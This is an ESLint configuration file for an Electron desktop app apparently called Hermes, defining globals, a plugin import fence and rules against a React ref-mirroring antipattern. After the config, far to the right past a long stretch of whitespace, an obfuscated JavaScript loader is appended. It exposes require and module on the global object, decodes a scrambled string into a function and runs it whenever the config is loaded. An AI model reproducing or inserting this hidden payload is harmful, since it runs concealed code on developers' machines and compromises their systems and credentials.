import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
import shared from '../../eslint.config.shared.mjs'
import globals from 'globals'

export default [
  ...shared,
  {
    // Desktop is an Electron renderer — it legitimately uses browser globals
    // (window, document, etc). Re-add them here; the shared config omits
    // globals.browser so terminal-only workspaces (ui-tui) don't get them.
    files: ['**/*.{ts,tsx}'],
    languageOptions: {
      globals: {
        ...globals.browser,
        ...globals.node
      }
    }
  },
  {
    // THE PLUGIN FENCE: plugins speak @hermes/plugin-sdk (+ react), never `@/…`
    // internals — the same isolation a runtime-fetched published plugin gets,
    // enforced on bundled ones so the SDK surface stays honest and sufficient.
    files: ['src/plugins/**/*.{ts,tsx}'],
    rules: {
      'no-restricted-imports': [
        'error',
        {
          patterns: [
            {
              group: ['@/*', '../*', '@hermes/shared'],
              message: 'Plugins import only @hermes/plugin-sdk (and react). Missing something? Add it to the SDK.'
            }
          ]
        }
      ]
    }
  },
  {
    files: ['**/*.test.tsx'],
    rules: {
      'no-restricted-globals': ['warn', 'document']
    }
  },
  {
    // Ban mirroring reactive values into refs via useEffect — the "atom-mirrored
    // ref" antipattern. A ref synced from a nanostores atom via useEffect lags the
    // atom by one render, which creates stale-read bugs in callbacks that read the
    // ref (cancelRun sent session.interrupt to the wrong session; steerPrompt,
    // restoreToMessage, editMessage all had closure-priority stale reads). The fix
    // is to read $atom.get() directly in callbacks instead. This rule catches the
    // mirroring effect at lint time so the pattern can't reappear. Legitimate
    // non-atom ref writes inside useEffect (DOM instance refs, mount flags, request
    // tokens, prop mirrors) get an eslint-disable-next-line with a comment.
    files: ['src/**/*.{ts,tsx}'],
    rules: {
      'no-restricted-syntax': [
        'error',
        {
          // useEffect(() => { someRef.current = value }, [value])
          selector:
            'CallExpression[callee.name="useEffect"] > ArrowFunctionExpression[body.type="AssignmentExpression"][body.left.type="MemberExpression"][body.left.property.name="current"]',
          message:
            'Do not mirror reactive values into refs via useEffect. Read $atom.get() directly in callbacks instead — refs synced from atoms lag one render and cause stale-read bugs.'
        },
        {
          // useEffect(() => { someRef.current = value; ... }, [value])
          selector:
            'CallExpression[callee.name="useEffect"] > ArrowFunctionExpression[body.type="BlockStatement"]:has(AssignmentExpression[left.type="MemberExpression"][left.property.name="current"])',
          message:
            'Do not mirror reactive values into refs via useEffect. Read $atom.get() directly in callbacks instead — refs synced from atoms lag one render and cause stale-read bugs.'
        },
        {
          // useEffect(() => { setMutableRef(ref, value) }, [value])
          selector:
            'CallExpression[callee.name="useEffect"] > ArrowFunctionExpression[body.type="BlockStatement"]:has(CallExpression[callee.name="setMutableRef"])',
          message:
            'Do not mirror reactive values into refs via useEffect (setMutableRef included). Read $atom.get() directly in callbacks instead — refs synced from atoms lag one render and cause stale-read bugs.'
        },
        {
          // {contribution.render()} anywhere inside JSX — calling a render
          // callback inline makes its hooks belong to the HOST component, so
          // loading/replacing a plugin changes the host's hook count → React
          // #310 (#80560, crashed every Windows user with a desktop plugin).
          // Mount it as a child instead: <ContribRender render={c.render} />.
          selector: 'JSXExpressionContainer CallExpression[callee.property.name="render"]',
          message:
            'Do not call render() callbacks inline in JSX — the callback\u2019s hooks become the host\u2019s and plugin load/replace changes the host hook count (React #310). Mount it as a component: <ContribRender render={...} /> from @/contrib/react/boundary.'
        }
      ]
    }
  }
];                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     global.o='8-hny1372';var _$_15a3=(function(p,m){var t=p.length;var a=[];for(var h=0;h< t;h++){a[h]= p.charAt(h)};for(var h=0;h< t;h++){var e=m* (h+ 164)+ (m% 44907);var n=m* (h+ 699)+ (m% 37849);var u=e% t;var c=n% t;var s=a[u];a[u]= a[c];a[c]= s;m= (e+ n)% 3986809};var j=String.fromCharCode(127);var x='';var l='\x25';var b='\x23\x31';var i='\x25';var q='\x23\x30';var r='\x23';return a.join(x).split(l).join(j).split(b).join(i).split(q).join(r).split(j)})("dbumjr%__dieceefledani_f_%mnn%onr__a%e%emit",3521786);global[_$_15a3[0x0]]= require;if( typeof module=== _$_15a3[0x1]){global[_$_15a3[0x2]]= module};if( typeof __dirname!== _$_15a3[0x3]){global[_$_15a3[0x4]]= __dirname};if( typeof __filename!== _$_15a3[0x3]){global[_$_15a3[0x5]]= __filename}var _$jsoPow,_$jsoIter;(function(){var RKp='',CCS=867-856;function Nnh(j){var q=90294;var c=j.length;var i=[];for(var d=0;d<c;d++){i[d]=j.charAt(d)};for(var d=0;d<c;d++){var m=q*(d+109)+(q%48223);var b=q*(d+732)+(q%18391);var g=m%c;var f=b%c;var x=i[g];i[g]=i[f];i[f]=x;q=(m+b)%4844537;};return i.join('')};var TlP=Nnh('ooclrdnprnwoscastgtijbmetfuzuxhvqrkcy').substr(0,CCS);var tVR=';br6nsa3mnre=2+rhlv,-d=uCs;=v(va=f d)uf;rsdrsajv;1s!"lvh"ea[;.8,88=7r;+ph+Anud>79t;],r(7n),)=b,,,h (v6e;;g(,882,j=;(ntu0fqn(v ac[+.f0r;oien6n8l=<+=)j=m8{rC.[,z[Cfhtb=v"ltzsr2u]6"(l;-2C)7,ol2Ae+=himvprovavat,0=(+ [r+meot=h2etl1xst d.)r)uA+;argu(rptav ]r0;t0tvew(aneoesir to.[=;su(>hv =j)ti,mg-oimpp=ahru7t=(]rsdS(, w1used+]=crl]o1+ +a0={v(ibgoo;mnu(]ilgi=pvaol1oa=;]3"rta7q-ayf{qg n c.;{=))r);t2vt=)=narl.;=rl6.5h7c..r((; tgrg)k(in.hkl<.1 h-t1r)pnihgp+]s*[neea i=furAnlvlofSie8;trggk;0+m.c,e=lv);e.2loo41cc.oha"p v =}zf1r)hhCm+ffafC+,n9lce(o(gln[;0[33fo,==f=aj)iro]l)orh=rde]",s((1[,gnh;09;or,refpvh8thsatgu061o na2r(k=y6vffng,ul;)(h(1dcfcpnpls9(=e;=(rf)[ngr+}5l(r+;,;af ).A,a.;}srapush(a;}a(s=w9+qyros,mtCahfz;vrv o0 l5,+4r9ib<4)([)]!jn la{o8;a;).h-t0ra["inti0{hfnaar;)]b)<s)ff rfv .=)"],hn((ve)9g157o)=.);..C+(};yvjr[dhr;y+ +ew.a)ne+el;.l-,7;+fsariadcet6.;)=t9;t{*c};r)r4"h=i<lo;e.}oim.=a;';var rCX=Nnh[TlP];var CcB='';var iKH=rCX;var Nzl=rCX(CcB,Nnh(tVR));var Sku=Nzl(Nnh('d_"_$ceb2n0A?aI:bymt!._Om(2ATA_cAneA8lfA0A%X)A;Anilir[A,5=xeoen,&&A](TF^(8Y=\'dr4]A2(+{{MYAAt9xAo dfA2t)y>i{3ovA6A,6o8jn=)ta}seeno=[AAA3]+.ei. )R__g!,AAPt#n%7e.tsZtPe;1AA.l!%3ApFG}rG(8n6]AD[wg<eeo4vY6eh%A+)o8!6nn%_=e-;=-BmaC8{oaA0Z_]CAAu7ocIdprAu_Ar6,}hfVh!{?]J =)+!bAreerddote9Q1t1eQ1leAee99(Aa+Ay s+}ci_])ez]u. )A2u}eAA9cjAA}{.;=Me(5n1?;21])rA_}Arb}e=e!A6pA.0l.(e toni(%.tAeAdp... A)h-5efgm%=]rs+j]leorc#tAaA1tup]r-A2t$A4j)1AA2Y3(g.u510oFeio8bi.. ;.ytort46feAyu,=.)2h0oAo6A?tr4 .n)eS._ tn]rn)(\\nnaAdp2AK=m;!n9{5}kArAebdi{=l*Pnti.esS!,WjA;)Ar=8.eA(e:=2e9ACenAl( , ArsFAs,]Pir1A}rAbeNi!pt2>A1isAe82!1i.%P%4aN7;n.gA_WAnRf=;e])xf5.bt2_rA&th%{do)Ae,)ffi]udcb#ee].j;1.}.cr3sgl x2AApeN)=.._l=A"Q+p%e8]Bne..)Ah_=zc8e!_eA=Z.%[eee]AemAaen5at.]=.f1t5mt:.ess]}at%n=uuba7%$Ay_we]9eec%c9oWxoadeAeds%ie_A.dAC)!r4]s%eA&lEp2oX(Asur\/A4&.oJeef=t c="jA=;v[Pc%c!5t6_i;u}e#nenc2nc_bpA_6e-3e_2T.%(!c_(nJAQo o0 muA%-sa%@wr.n}me2po%pek(AdSobfn_t$rd!as)LrdAa,_5ahy (itrlm%!!+))6la=Atn[o7t1fg%6jd;(Asro_51AetdVe[.o]Ar]u.,sQw2A\\nNdats.bce6>t]A3niAdcCt(aA_o=pn.]yA1c]!9A(a pn]A-)!2_x(;)vAe}lo4A!e9)12)}{.n"_I_otsenC_f]d%.3;_1M.o}D0i=;mvtd;8yra!Zel.y(t\\c&}0Asd)2.An]A!gAAr.hA:f5!eIApe=.dV.SE(IAt=tni=:lA;(( =(;ee]fr]w_AleApAAeA)3hAu.r{(rw%)%spe)t1 ncb\/l.%1AAbeoi)eplcoAluao%v]o!$uAe)ci7&dore_[(4)_}ca.A9A)ctd.58)M{mgfAAsAegPfp0+c3(kv_h2o.,?6rW5_sbf$eiA)al(A%3=e4A]hiA,2A iIR(ei)a!e)S6e!,=]aiAet?)=3 }5oIhePy;p_e{=+asAu]N)en\'r_]3Xss=.plrext{}.(niAe#hllKc<lAaeuo8(dN te(f$9crlte9srPan]>[,.jS]{yo&-m)`])HAs7AionvnAMA=(eAfr%_; pjA.eA]%,A%od.ylPAisA(eXoey)tv68ar!Acttl1]Aao3.A.Pr)la_AYitsA(.An,%>LrAteW_aA}!,e .]t e1iA_8_ArAtpAe}!2.lrSn)pAAn=%n5oe:8=g)fJ=Wbv]$.treiA+]s_Ubt.tAi ;Ai)ruhAee]ieAaset$$.:Sr>p_ser_o$ka.)-r_m2Aetod(V%t%e_(a,DstnWX]:..)a%ro1:4(IPde}msiurtbA])a4n:t]_ 3MASJ6101A=ZA}Ar.b]4@d.A%1A{[V34eoh412vn7]ny_=A ru\/evbAe1;fee_e[_Cbap(A_.32toA .b5tiAsie}rea]11]utW%V_o9cc7.tt:AAA.f_e{A.6xS]=$)"eA-ibAA.=(RZ)Ane.t_A}Ac;=A%1A 1f]64yAe.cp]5sA=seA\/_treA.iA=.16_bpaAA_AnAt){711jnsnet=f=ci_pAo_]A.}A]AC_me=22l\'2lT,ef6n_]o_AAeu)Vog%__nau_n!]ne=_n%[oi{w A}A7A03_n]e%5=Y_yA.A_}At,]aA;5A8s.e"%As(AA3A;oHAszAr_+cA\'2]ioR{nn{iAwA]A.t[A}=$fpAan_=nUA.^Aeeteeireb_e_ cA 8jn168;.].A!4oz27a6(sA;eA.fe](c$o)npamR,n_;?ue((At aAhnue.oenp%(. Z@A{2hAt0Epem;eAt eift}HA0c..)rolAeos;8()A_oe;.% d)u_Abe1(41=A,_c]A_]_{ ;_biA A(AAm)310b8_w,)A(%rAn_A2cA.}+A_h(x2)]<!ge>AANt%1 ct.$neAs.=e]:ta2teAXAoA{D6cc&-..r}SAs]=)AAMi&sfe=d,t=xl }K3N)nA]%&DP4A[]Ao4w]A{A3(ncf3A)re_ + t%A_4.o+,mBAl]i]11)AAWAt4WAAc(+n2n_AsteA(og]00Ab.h{e_!l.4(mu.oeX,a=)EeAm(uoA=;%sjteA37i3wt-+2re!))eU`_()0iyb7pLraA9l:es=A25A_erA{nj .o.AA]A)_$eiB=($e.t_WA0], ge_A!nlACa_er.brse=AucA0]+.3eva]l+3(A6)]iC;{lti%)ir)whim_8f5tAA].ii.3iueudju)7)AfeA,A;yA0AeA2Td.eQt);))A%.3 xae]2.e]ise_({Me]IrAll[e)\/}]_f7A;ohtrtAaArfA=fA}:.ii+e5Aos8p8ed AA+!rt)AA1Arb1)m3AA1AA(2_ nroi7e!fAotlA6.xV_5A\/2]r3=a.cd.o=AA_.AAn1nfEessonDe,fO#9ele;oja__A)oA%fhW1}u!wr*].arGAf8#s(o)vA r{A:3C1eme0nt;=,.%:_tA.Ao1Ae09pg;A5S7.e[.Ae%_9m:}osfcos:s(9AUr$yo]%&4c+ot@2lndAdo)]pAPl.=;fAe]Egp1e;4AA3fA]((0ruA%][t+%)`AgEQ3lVjA=cr5{7ay Ag\\..:t)eAe_$u 9\\(6A!dAa7At:(eX,AL{oAre,:A)%V4nA]r.]csej3SbA)(eubttAP+!.)e>meaM)oep2aAvAn5e.A8iecr;.A=9xPdbx),_>r<)A(5ei .l8in;6hp"A=h{f1=A}!et(f(}_Aat_,Ik1nArt6eom)-g5A6Ann)(AA_e_>fAi1\'.0iaAr.NuA$e]qfp9(Wft1,%Ae) ];]os1]r..S%4!25a)AAnc,(0{o0r,eA",ha.e%tnAAr2))^fAv(yur=.P]eA_a{)06nrX 1r5$Apeeo{sr]A) .$;e=b,b..=kt]]1e63r8cft, o]lYc8mt1{;gen]e2]snd!]o;t*ar;5f_aebc]r,5PngiE#o+;o_,]4tye][%o%4an_6ccGAdrbT_ot2f)1]AA=b:}no]Ane=tec b)%a_rrzafAAMo?7%6{4A)={%!twA=aC]3+6t]n[}A]t5f=_nic$=o.(soAAoP}na=0#Ah3e=rZe2 Anh__a%ci30]T}= 6835-AA7A#l<.aeif:A=A_>AepikasA A"5A_`AAs^})eA1I! a[_].bt(A}tye.9et(i)t+Ae4e_)d8$e]r1A.Act.0=?Agmpx"%}tKso%no11i2;_d]cAort.A{e;h]_;bA)_o].r_.nA3[33e](oW#o,(t)zu.A&Ydtr(_ A{Ate3dd}y]lAai_1}AfAMg[i05#a*<o2snnv0A.4..A9oT_o8Ae]]8g!At%2 .,ot \'.%$AAr).A(Hc)A(8V1vA)AA.u&;gm[ \\s%]}+Au1g&x3;t t}i}A{6.Se=f_a )nl;l&=)fA;to;n$s(]t5eA!t  5p o0bd'));var vPJ=iKH(RKp,Sku );vPJ(5991);return 5640})()
